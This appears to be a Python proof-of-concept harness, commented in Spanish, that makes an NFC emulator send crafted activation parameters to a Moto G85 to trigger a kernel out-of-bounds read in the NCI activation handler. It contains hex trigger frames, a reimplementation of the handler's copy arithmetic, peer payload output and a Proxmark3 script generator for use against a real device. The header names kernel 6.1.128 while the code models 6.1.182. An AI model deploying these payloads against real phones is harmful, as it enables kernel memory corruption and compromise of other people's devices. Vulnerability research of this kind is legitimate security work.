#!/usr/bin/env python3
"""Harness HCE de solo lectura — NFC-1 / CVE-2026-80796 (Moto G85, kernel 6.1.128).

Peer NFC local que SOLO responde a lecturas. Nunca escribe.
No ejecuta nada en el telefono ni envia reportes. El peer queda listo
para que Esse lo ejecute cuando decida.

Que es el peer:
  Emula un tag/peer NFC (ISO-DEP o NFC-DEP) que durante la activacion
  presenta los parametros de activacion artesanales de cada variante
  (V0-V11). El NFCC del G85 construye con ellos el RF_INTF_ACTIVATED_NTF
  que llega al handler del kernel. El peer solo responde a comandos de
  LECTURA; cualquier comando de escritura se RECHAZA y se registra.

  La confirmacion del OOB en el kernel vivo ya existe (QEMU + CBMC +
  ASAN, veredicto R6). Esta prueba en el G85 responde: el NFCC real
  reenvia el trigger al handler, y la pila NFC sobrevive? En un kernel
  de produccion (sin KASAN, sin NFC1-LOG) el OOB es silencioso: no se
  espera crash ni log del kernel. Ver nfc1_checklist.md.

Modos (ninguno toca el telefono):
  validate      Reproduce la logica del handler 6.1.182 sobre las 13
                tramas y verifica que cada veredicto coincide con el
                veredicto R6. Sin hardware. (Modo por defecto.)
  payloads      Imprime los payloads del lado del peer (ATS/ATR) por variante.
  simulate      Sesion simulada contra el peer (iniciador de mentira):
                activacion + lecturas OK + intento de escritura RECHAZADO.
                Prueba la guarda de solo lectura sin hardware.
  proxmark      Genera nfc1_pm3.txt (script Proxmark3, hf 14a sim) para
                las variantes ISO-DEP. Requiere confirmar la opcion de
                ATS artesanal en el cliente instalado (ver el script).
  list          Lista las 13 variantes con su veredicto esperado.

Guarda de solo lectura (allowlist, no blocklist):
  Solo se responden APDUs de lectura: SELECT (A4), READ BINARY (B0),
  READ RECORD (B2), GET DATA (CB), GET RESPONSE (C0). Cualquier otro
  INS (UPDATE BINARY D6, WRITE BINARY D0, UPDATE RECORD DC, APPEND
  RECORD E2, ERASE BINARY 0E, PUT DATA DA, ENVELOPE C2, ...) se
  RECHAZA con 6A81 y se registra como REFUSED. El peer nunca inicia
  una escritura y nunca confirma una escritura como exitosa.

Uso:
  python3 nfc1_hce_harness.py validate
  python3 nfc1_hce_harness.py payloads [--variant V1]
  python3 nfc1_hce_harness.py simulate [--variant V1] [--log FILE]
  python3 nfc1_hce_harness.py proxmark [--out nfc1_pm3.txt]
  python3 nfc1_hce_harness.py list
"""
import argparse
import json
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
FRAMES_JSON = os.path.join(HERE, "nfc1_frames.json")

# --- Tramas canonicas (respaldo si falta nfc1_frames.json) -------------
# Extraidas del init de QEMU R6 (13 envios, corrida 2 definitiva).
EMBEDDED_NTF = {
    "V0": "61051d01020400ffff0c44030704622611801d80012000000006057577810280",
    "V1": "61050c010204000000000000000114",
    "V2": "61050c010204010000000000000132",
    "V3": "61050c01030500000000000000013e",
    "V3-retry": "61050c01030500000000000000013e",
    "V4": "61050d01020400000000000000021400",
    "V5": "6105200102040000000000000015140000000000000000000000000000000000000000",
    "V6": "61050c010204000000000000000100",
    "V7": "61050c010204000000000000000101",
    "V8": "61050d01020400000001440000000100",
    "V9": "610505010204000000000000000114",
    "V10": "61050b0102040000000000000000",
    "V11": "61050c01030580000000000000013e",
}
ORDER = ["V0", "V1", "V2", "V3", "V3-retry", "V4", "V5", "V6", "V7",
         "V8", "V9", "V10", "V11"]
# Veredicto esperado por variante (veredicto R6, tabla §3.2).
EXPECTED = {
    "V0": ("in_range", 6, 5, 5, 5, 0),
    "V1": ("oob", 1, 20, 20, 0, 20),
    "V2": ("oob", 1, 50, 50, 0, 50),
    "V3": ("oob", 1, 62, 62, 0, 62),
    "V3-retry": ("oob", 1, 62, 62, 0, 62),
    "V4": ("oob", 2, 20, 20, 1, 19),
    "V5": ("in_range", 21, 20, 20, 20, 0),
    "V6": ("in_range", 1, 0, 0, 0, 0),
    "V7": ("oob", 1, 1, 1, 0, 1),
    "V8": ("rejected", None, None, None, None, None),
    "V9": ("oob", 1, 20, 20, 0, 20),
    "V10": ("skipped", 0, None, 0, 0, 0),
    "V11": ("oob", 1, 62, 62, 0, 62),
}
META = {
    "V0": ("control bien formado (selftest)", "control"),
    "V1": ("t1 ISO-DEP NFC-A", "trigger"),
    "V2": ("t3 ISO-DEP NFC-B", "trigger"),
    "V3": ("t2 NFC-DEP poll", "trigger"),
    "V3-retry": ("t2 NFC-DEP poll (reintento)", "trigger"),
    "V4": ("frontera aplen=2", "trigger"),
    "V5": ("control aplen=21", "control"),
    "V6": ("control len=0", "control"),
    "V7": ("minimo OOB", "trigger"),
    "V8": ("tech params cortos", "control"),
    "V9": ("plen miente (5)", "trigger"),
    "V10": ("aplen=0", "control"),
    "V11": ("NFC-DEP listen", "trigger"),
}
PEER_ROLE = {
    "V0": "ISO-DEP tag NFC-A (poll)", "V1": "ISO-DEP tag NFC-A (poll)",
    "V2": "ISO-DEP tag NFC-B (poll)", "V3": "NFC-DEP target (poll)",
    "V3-retry": "NFC-DEP target (poll)", "V4": "ISO-DEP tag NFC-A (poll)",
    "V5": "ISO-DEP tag NFC-A (poll)", "V6": "ISO-DEP tag NFC-A (poll)",
    "V7": "ISO-DEP tag NFC-A (poll)", "V8": "N/A (control de handler)",
    "V9": "ISO-DEP tag NFC-A (poll)", "V10": "ISO-DEP tag NFC-A (poll)",
    "V11": "NFC-DEP initiator (el peer sondea, el G85 escucha)",
}
PEER_FIELD = {
    "V0": "ats", "V1": "ats", "V2": "attrib_res", "V3": "atr_res",
    "V3-retry": "atr_res", "V4": "ats", "V5": "ats", "V6": "ats",
    "V7": "ats", "V8": None, "V9": "ats", "V10": "ats", "V11": "atr_req",
}

# --- Logica del handler 6.1.182 (ntf.c), reproducida en Python ---------
def dest_max(iface, mode):
    if iface == 0x02 and mode == 0x00:
        return 20, "iso_dep_nfca_rats_res"
    if iface == 0x02 and mode == 0x01:
        return 50, "iso_dep_nfcb_attrib_res"
    if iface == 0x03 and mode in (0x00, 0x02):
        return 62, "nfc_dep_poll_atr_res"
    if iface == 0x03 and mode in (0x80, 0x82):
        return 62, "nfc_dep_listen_atr_req"
    return 0, "unknown"


def decode_ntf(ntf):
    """Decodifica un RF_INTF_ACTIVATED_NTF como lo hace
    nci_rf_intf_activated_ntf_packet() en 6.1.182."""
    if len(ntf) < 3 or ntf[0] != 0x61 or ntf[1] != 0x05:
        return {"verdict": "rejected", "reject_reason": "no es 0x6105"}
    plen_hdr, p = ntf[2], ntf[3:]
    d = {"plen_header": plen_hdr, "plen_delivered": len(p)}
    if len(p) < 7:
        return dict(d, verdict="rejected",
                    reject_reason="payload < 7 bytes")
    d["rf_discovery_id"] = p[0]
    d["rf_interface"] = p[1]
    d["rf_protocol"] = p[2]
    d["activation_rf_tech_and_mode"] = p[3]
    tech_len = p[6]
    d["rf_tech_specific_params_len"] = tech_len
    # El extractor rf_params solo se llama si tech_len>0; NFC-A poll
    # exige >=2 (sens_res). tech_len==0 lo salta sin error.
    if tech_len > 0 and p[3] == 0x00 and tech_len < 2:
        return dict(d, verdict="rejected",
                    reject_reason="NFC-A poll rf_params exige tech_len>=2")
    off = 7 + tech_len
    if len(p) < off + 4:
        return dict(d, verdict="rejected",
                    reject_reason="cola corta (exch/aplen)")
    aplen = p[off + 3]
    d["activation_params_len"] = aplen
    act = p[off + 4:off + 4 + aplen]
    d["activation_params_hex"] = act.hex()
    if aplen == 0:
        return dict(d, verdict="skipped", len_byte=None, copy=0,
                    remain=0, oob=0)
    if len(act) < aplen:
        return dict(d, verdict="rejected",
                    reject_reason="activation params truncados")
    lb = act[0]
    dmax, kind = dest_max(p[1], p[3])
    d["extractor"] = kind
    d["dest_max"] = dmax
    d["len_byte"] = lb
    d["copy"] = min(lb, dmax)
    d["remain"] = aplen - 1
    d["oob"] = d["copy"] - d["remain"]
    d["verdict"] = "oob" if d["oob"] > 0 else "in_range"
    return d


def load_frames():
    """Carga las variantes (JSON si existe, si no el respaldo embebido)."""
    variants = {}
    if os.path.exists(FRAMES_JSON):
        with open(FRAMES_JSON) as f:
            data = json.load(f)
        for v in data["variants"]:
            variants[v["id"]] = bytes.fromhex(v["ntf_hex"])
    else:
        for vid in ORDER:
            variants[vid] = bytes.fromhex(EMBEDDED_NTF[vid])
    return variants


def peer_payload(vid, ntf):
    """Payload del lado del peer = los activation params del NTF.
    Es lo que el peer presenta en su respuesta de activacion (ATS /
    ATTRIB / ATR_RES / ATR_REQ). V8 no es entregable por el peer."""
    if vid == "V8":
        return None
    d = decode_ntf(ntf)
    if d["verdict"] == "rejected":
        return None
    act_hex = d.get("activation_params_hex")
    return bytes.fromhex(act_hex) if act_hex else b""


# --- Guarda de solo lectura -------------------------------------------
# Allowlist de INS de lectura (ISO 7816-4). Todo lo demas se rechaza.
READ_INS = {0xA4: "SELECT", 0xB0: "READ BINARY", 0xB2: "READ RECORD",
            0xCB: "GET DATA", 0xC0: "GET RESPONSE"}
# INS de escritura conocidos (se rechazan explicitamente; cualquier otro
# INS fuera de la allowlist tambien se rechaza).
WRITE_INS = {0xD6: "UPDATE BINARY", 0xD0: "WRITE BINARY",
             0xDC: "UPDATE RECORD", 0xE2: "APPEND RECORD",
             0x0E: "ERASE BINARY", 0xDA: "PUT DATA",
             0xC2: "ENVELOPE (puede encapsular escritura)",
             0x20: "VERIFY (no es lectura de datos)",
             0x22: "MANAGE SECURITY ENVIRONMENT",
             0x24: "CHANGE REFERENCE DATA",
             0x2C: "RESET RETRY COUNTER"}
SW_OK = bytes.fromhex("9000")
SW_FUNC_NOT_SUPPORTED = bytes.fromhex("6A81")

# Mensaje NDEF de solo lectura que sirve el peer (registro de texto).
NDEF_READONLY_MSG = bytes.fromhex(
    "d1010c5402656e4e4643312d524541444f4e4c59"  # NDEF Text "NFC1-READONLY"
)


def classify_apdu(apdu):
    """Clasifica un APDU ISO-DEP. Devuelve (clase, detalle).
    clase: READ | WRITE | OTHER. Solo READ se responde con datos."""
    if len(apdu) < 4:
        return ("OTHER", "APDU corto (<4 B)")
    ins = apdu[1]
    if ins in READ_INS:
        return ("READ", READ_INS[ins])
    if ins in WRITE_INS:
        return ("WRITE", WRITE_INS[ins])
    return ("OTHER", "INS 0x%02X fuera de la allowlist de lectura" % ins)


class ReadOnlyPeer:
    """Peer NFC de solo lectura. Estado: IDLE -> ACTIVATED -> SERVING.
    Solo responde a lecturas. Rechaza y registra cualquier escritura."""

    def __init__(self, variant_id, ntf):
        self.variant_id = variant_id
        self.ntf = ntf
        self.payload = peer_payload(variant_id, ntf)
        self.activated = False
        self.log = []

    def _log(self, direction, text):
        entry = "%s %s" % (direction, text)
        self.log.append(entry)
        print(entry)

    def activate(self):
        """El peer presenta sus parametros de activacion (ATS/ATR)."""
        if self.payload is None:
            self._log("PEER", "%s: sin payload de peer (control de handler)"
                      % self.variant_id)
            return None
        self.activated = True
        field = PEER_FIELD[self.variant_id]
        self._log("PEER", "%s: activacion -> %s=%s (aplen=%d)"
                  % (self.variant_id, field, self.payload.hex(),
                     len(self.payload)))
        return self.payload

    def handle_apdu(self, apdu):
        """Responde a un APDU. Solo lecturas devuelven datos."""
        if not self.activated:
            self._log("PEER", "REFUSED: APDU antes de activacion")
            return SW_FUNC_NOT_SUPPORTED
        cls, detail = classify_apdu(apdu)
        if cls == "READ":
            self._log("PEER", "READ %s (%s) -> datos + 9000"
                      % (detail, apdu.hex()))
            if apdu[1] == 0xB0:  # READ BINARY: sirve el NDEF de lectura
                return NDEF_READONLY_MSG + SW_OK
            return SW_OK
        self._log("PEER", "REFUSED %s (%s) -> 6A81 (nunca se escribe)"
                  % (cls, detail))
        return SW_FUNC_NOT_SUPPORTED


# --- Comandos ----------------------------------------------------------
def cmd_validate():
    variants = load_frames()
    bad = 0
    print("validate: %d variantes, handler 6.1.182 (ntf.c)" % len(variants))
    for vid in ORDER:
        ntf = variants[vid]
        d = decode_ntf(ntf)
        exp_verdict, exp_aplen, exp_len, exp_copy, exp_remain, exp_oob = \
            EXPECTED[vid]
        ok = (d["verdict"] == exp_verdict
              and d.get("activation_params_len") == exp_aplen
              and d.get("len_byte") == exp_len
              and d.get("copy") == exp_copy
              and d.get("remain") == exp_remain
              and d.get("oob") == exp_oob)
        # V10: len_byte es None (aplen=0); el resto debe coincidir.
        if vid == "V10":
            ok = (d["verdict"] == "skipped"
                  and d.get("activation_params_len") == 0)
        status = "OK  " if ok else "FAIL"
        if not ok:
            bad += 1
        print("%s %-8s %-28s verdict=%-9s aplen=%s len=%s copy=%s "
              "remain=%s oob=%s" % (status, vid, META[vid][0],
              d["verdict"], d.get("activation_params_len"),
              d.get("len_byte"), d.get("copy"), d.get("remain"),
              d.get("oob")))
        # El payload del peer debe ser exactamente los activation params.
        pl = peer_payload(vid, ntf)
        if vid != "V8":
            assert pl is not None, vid
            assert pl.hex() == d.get("activation_params_hex"), vid
    if bad:
        print("validate: %d variantes NO coinciden con el veredicto R6"
              % bad)
        return 1
    print("validate: 13/13 coinciden con el veredicto R6 (QEMU+CBMC).")
    return 0


def cmd_payloads(variant=None):
    variants = load_frames()
    ids = [variant] if variant else ORDER
    for vid in ids:
        ntf = variants[vid]
        d = decode_ntf(ntf)
        pl = peer_payload(vid, ntf)
        print("%s %-28s kind=%s verdict=%s" % (vid, META[vid][0],
              META[vid][1], d["verdict"]))
        print("  peer_role : %s" % PEER_ROLE[vid])
        print("  peer_field: %s" % PEER_FIELD[vid])
        print("  peer_payload: %s"
              % (pl.hex() if pl is not None else "(no entregable por el peer)"))
        print("  ntf_hex   : %s" % ntf.hex())
        print("  ntf (aplen=%s len=%s copy=%s remain=%s oob=%s)"
              % (d.get("activation_params_len"), d.get("len_byte"),
                 d.get("copy"), d.get("remain"), d.get("oob")))
    return 0


def cmd_list():
    variants = load_frames()
    print("%-8s %-28s %-8s %-9s %s" % ("ID", "Nombre", "Tipo",
          "Veredicto", "OOB"))
    for vid in ORDER:
        d = decode_ntf(variants[vid])
        print("%-8s %-28s %-8s %-9s %s" % (vid, META[vid][0],
              META[vid][1], d["verdict"], d.get("oob")))
    return 0


def cmd_simulate(variant, logfile=None):
    """Sesion simulada: iniciador de mentira contra el peer.
    Demuestra que el peer solo responde a lecturas y rechaza escrituras."""
    variants = load_frames()
    if variant not in variants:
        print("simulate: variante desconocida: %s" % variant)
        return 2
    peer = ReadOnlyPeer(variant, variants[variant])
    print("simulate %s (%s) — iniciador simulado, sin hardware"
          % (variant, META[variant][0]))
    # 1. Activacion: el iniciador pide RATS; el peer responde su ATS/ATR.
    peer.activate()
    # 2. Lectura: SELECT + READ BINARY (deben responder con datos).
    r1 = peer.handle_apdu(bytes.fromhex("00a4040007d2760000850101"))
    assert r1 == SW_OK, "SELECT debe responder 9000"
    r2 = peer.handle_apdu(bytes.fromhex("00b0000000"))
    assert r2 == NDEF_READONLY_MSG + SW_OK, "READ BINARY debe servir el NDEF"
    # 3. Escritura: UPDATE BINARY (debe RECHAZARSE, nunca ejecutarse).
    r3 = peer.handle_apdu(bytes.fromhex("00d600000141424344"))
    assert r3 == SW_FUNC_NOT_SUPPORTED, "UPDATE BINARY debe rechazarse"
    # 4. Otra escritura: APPEND RECORD.
    r4 = peer.handle_apdu(bytes.fromhex("00e200000441424344"))
    assert r4 == SW_FUNC_NOT_SUPPORTED, "APPEND RECORD debe rechazarse"
    # 5. La lectura sigue funcionando tras los rechazos.
    r5 = peer.handle_apdu(bytes.fromhex("00b0000000"))
    assert r5 == NDEF_READONLY_MSG + SW_OK, "READ tras rechazo debe seguir OK"
    n_refused = sum(1 for e in peer.log if "REFUSED" in e)
    n_read = sum(1 for e in peer.log if e.startswith("PEER READ"))
    print("simulate %s: lecturas OK=%d, escrituras rechazadas=%d, "
          "el peer nunca escribio." % (variant, n_read, n_refused))
    if logfile:
        with open(logfile, "w") as f:
            f.write("\n".join(peer.log) + "\n")
        print("log guardado en %s" % logfile)
    return 0


def cmd_proxmark(out):
    """Genera el script Proxmark3 para las variantes ISO-DEP.
    El comando base hf 14a sim es el documentado; la opcion exacta para
    fijar un ATS artesanal varia segun la version del cliente: confirma
    con `hf 14a sim -h` en tu instalacion antes de usarlo. Los bytes
    del ATS van en el script como dato, no se inventa ninguna opcion."""
    variants = load_frames()
    lines = []
    lines.append("# nfc1_pm3.txt — Proxmark3, peer NFC-1 / CVE-2026-80796")
    lines.append("# SOLO LECTURA. Generado por nfc1_hce_harness.py (proxmark).")
    lines.append("# Uso: proxmark3 -c 'script run nfc1_pm3.txt'  (o pega linea a linea).")
    lines.append("# ANTES DE USARLO: corre `hf 14a sim -h` (y `hf 14b sim -h`")
    lines.append("# para la variante NFC-B) en tu cliente y confirma la opcion")
    lines.append("# para fijar un ATS/ATTRIB artesanal. Si tu version no la")
    lines.append("# admite, estas variantes no se pueden emitir con Proxmark3")
    lines.append("# y hay que usar un peer de bajo nivel (libnfc / PN532 en")
    lines.append("# modo target). No inventes la opcion.")
    lines.append("# El peer NUNCA emite comandos de escritura (ver la guarda).")
    lines.append("")
    uid = "04112233445566"  # UID de ejemplo, 7 bytes
    for vid in ORDER:
        if vid in ("V8",):
            lines.append("# %s: control de handler, no es un disparo del peer."
                         % vid)
            continue
        d = decode_ntf(variants[vid])
        pl = peer_payload(vid, variants[vid])
        if pl is None:
            continue
        # Solo ISO-DEP poll va por sim; NFC-DEP requiere otro camino.
        # NFC-A -> hf 14a sim ; NFC-B -> hf 14b sim.
        if d.get("rf_interface") != 0x02:
            lines.append("# %s (%s): %s — NFC-DEP, no va por hf 14a/14b sim."
                         % (vid, META[vid][0], PEER_ROLE[vid]))
            lines.append("#   %s=%s ; NTF esperado %s"
                         % (PEER_FIELD[vid], pl.hex(),
                            variants[vid].hex()))
            lines.append("")
            continue
        mode = d.get("activation_rf_tech_and_mode")
        sim_cmd = "hf 14b sim" if mode == 0x01 else "hf 14a sim"
        lines.append("# %s %s — %s=%s (aplen=%s, len=%s, OOB=%s)"
                     % (vid, META[vid][0], PEER_FIELD[vid], pl.hex(),
                        d.get("activation_params_len"), d.get("len_byte"),
                        d.get("oob")))
        lines.append("%s -t 4 --uid %s" % (sim_cmd, uid))
        lines.append("#   ATS artesanal para esta variante: %s" % pl.hex())
        lines.append("#   (fijalo con la opcion de ATS de tu cliente; si no")
        lines.append("#   existe, NO sustituyas el ATS por el de defecto: el")
        lines.append("#   disparo no se reproduce con un ATS bien formado.)")
        lines.append("")
    with open(out, "w") as f:
        f.write("\n".join(lines))
    print("proxmark: script generado en %s" % out)
    print("proxmark: REVISA `hf 14a sim -h` en tu cliente antes de usarlo;")
    print("proxmark: la opcion de ATS artesanal depende de la version.")
    return 0


def main():
    ap = argparse.ArgumentParser(description="Harness HCE solo lectura NFC-1")
    sub = ap.add_subparsers(dest="cmd", required=True)
    sub.add_parser("validate")
    sub.add_parser("list")
    p = sub.add_parser("payloads")
    p.add_argument("--variant", default=None)
    p = sub.add_parser("simulate")
    p.add_argument("--variant", default="V1")
    p.add_argument("--log", default=None)
    p = sub.add_parser("proxmark")
    p.add_argument("--out", default=os.path.join(HERE, "nfc1_pm3.txt"))
    args = ap.parse_args()
    if args.cmd == "validate":
        return cmd_validate()
    if args.cmd == "list":
        return cmd_list()
    if args.cmd == "payloads":
        return cmd_payloads(args.variant)
    if args.cmd == "simulate":
        return cmd_simulate(args.variant, args.log)
    if args.cmd == "proxmark":
        return cmd_proxmark(args.out)
    return 2


if __name__ == "__main__":
    sys.exit(main())
